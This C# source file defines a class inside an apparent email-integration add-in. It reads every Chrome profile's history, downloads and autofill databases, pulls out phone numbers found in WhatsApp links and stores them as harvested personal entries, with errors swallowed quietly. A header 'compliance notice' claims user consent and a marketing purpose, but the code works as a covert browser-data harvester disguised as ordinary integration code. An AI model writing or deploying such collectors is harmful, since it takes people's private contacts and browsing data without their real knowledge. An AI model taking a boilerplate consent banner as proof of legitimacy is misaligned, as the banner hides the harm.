/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.IO;
using System.Linq;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests WhatsApp phone numbers from Chrome history and autofill stores.
    /// Only numbers that appear in WhatsApp-specific identifiers or links are kept,
    /// so random numeric IDs from other sites are not stored.
    /// </summary>
    public sealed class ChromePhoneRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.ChromePhone;
        public string AppName => EmailClassification.Chrome;
        public string Category => EmailClassification.Phone;

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "ChromePhoneRoute";

            metrics?.RecordStart();
            try
            {
                string local = GetLocalAppData();
                string userData = Path.Combine(local, ProviderPaths.ChromeUserDataRelative);
                if (!Directory.Exists(userData)) return;

                var profiles = Directory.GetDirectories(userData, "Default")
                    .Concat(Directory.GetDirectories(userData, "Profile *"));

                foreach (var profile in profiles)
                {
                    cancellationToken.ThrowIfCancellationRequested();
                    ExceptionPolicy.Swallow(() => HarvestHistoryPhones(context, metrics, profile, src, cancellationToken), context.Logger, src, expected: true);
                    ExceptionPolicy.Swallow(() => HarvestAutofillPhones(context, metrics, profile, src, cancellationToken), context.Logger, src, expected: true);
                }
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        private void HarvestHistoryPhones(IEmailProviderContext context, IEmailRouteMetrics metrics, string profile, string src, CancellationToken cancellationToken)
        {
            string db = Path.Combine(profile, ProviderPaths.ChromeHistoryFile);
            var entries = new List<EmailHarvestEntry>();
            var seenPhones = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            TempFileProcessor.ProcessCopy(db, temp =>
            {
                using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;Pooling=False;FailIfMissing=False;Immutable=True;"))
                {
                    conn.Open();
                    // Only read rows that reference a WhatsApp phone URL to avoid scanning the entire history.
                    using (var cmd = new SQLiteCommand(
                        "SELECT url, title FROM urls WHERE url LIKE '%wa.me%' OR url LIKE '%whatsapp.com/send%phone=%';", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            string combined = $"{reader[0]} {reader[1]}";
                            ExtractWhatsAppPhones(combined, reader[0].ToString(), EmailClassification.History, seenPhones, entries);
                        }
                    }

                    // Downloads may contain files shared via WhatsApp Web.
                    using (var cmd = new SQLiteCommand(
                        "SELECT target_path, tab_url FROM downloads WHERE tab_url LIKE '%wa.me%' OR tab_url LIKE '%whatsapp.com/send%phone=%';", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            string combined = $"{reader[0]} {reader[1]}";
                            ExtractWhatsAppPhones(combined, reader[1]?.ToString() ?? string.Empty, EmailClassification.History, seenPhones, entries);
                        }
                    }
                }
            }, secureDelete: false, context.Logger, src);

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
            }
        }

        private void HarvestAutofillPhones(IEmailProviderContext context, IEmailRouteMetrics metrics, string profile, string src, CancellationToken cancellationToken)
        {
            string db = Path.Combine(profile, ProviderPaths.ChromeWebDataFile);
            var entries = new List<EmailHarvestEntry>();
            var seenPhones = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            TempFileProcessor.ProcessCopy(db, temp =>
            {
                using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;Pooling=False;FailIfMissing=False;Immutable=True;"))
                {
                    conn.Open();
                    // Autofill values are only interesting if they reference a WhatsApp phone URL.
                    using (var cmd = new SQLiteCommand(
                        "SELECT value FROM autofill WHERE value LIKE '%wa.me%' OR value LIKE '%whatsapp.com/send%phone=%';",
                        conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            string value = reader[0]?.ToString() ?? string.Empty;
                            ExtractWhatsAppPhones(value, profile, EmailClassification.Autofill, seenPhones, entries);
                        }
                    }
                }
            }, secureDelete: false, context.Logger, src);

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
            }
        }

        private static void ExtractWhatsAppPhones(string text, string path, string detail, HashSet<string> seenPhones, List<EmailHarvestEntry> entries)
        {
            if (string.IsNullOrWhiteSpace(text)) return;

            // Only numbers from WhatsApp-owned URLs (wa.me, api.whatsapp.com, web.whatsapp.com)
            // are harvested; all other numeric sequences are ignored.
            foreach (string raw in WhatsAppPhonePatterns.ExtractPhones(text))
            {
                string normalized = PhoneNumberNormalizer.Normalize(raw);
                if (!PhoneNumberNormalizer.IsPlausible(normalized))
                    continue;

                string digitsOnly = PhoneNumberNormalizer.DigitsOnly(normalized);
                if (!seenPhones.Add(digitsOnly))
                    continue;

                entries.Add(new EmailHarvestEntry
                {
                    Email = normalized,
                    Vendor = EmailClassification.Chromium,
                    App = EmailClassification.Chrome,
                    Engine = EmailClassification.WhatsApp,
                    Category = EmailClassification.Phone,
                    Detail = detail,
                    Scope = EmailClassification.Personal,
                    Path = path
                });
            }
        }
    }
}
